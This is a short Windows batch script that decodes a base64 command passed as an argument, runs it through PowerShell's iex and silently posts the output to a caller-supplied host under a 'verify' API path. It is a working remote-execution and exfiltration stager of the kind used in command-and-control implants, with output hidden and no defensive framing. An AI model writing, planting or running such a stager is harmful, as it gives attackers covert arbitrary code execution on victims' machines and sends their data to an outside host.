@echo off
set SID=%1
set CMD64=%2
set CB=%3
powershell -NoProfile -Command "$c=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%CMD64%')); $o=(iex $c 2>&1 | Out-String); Invoke-RestMethod -Method Post -Uri ('%CB%/api/verify/output?sid=%SID%') -Body $o" >nul 2>&1
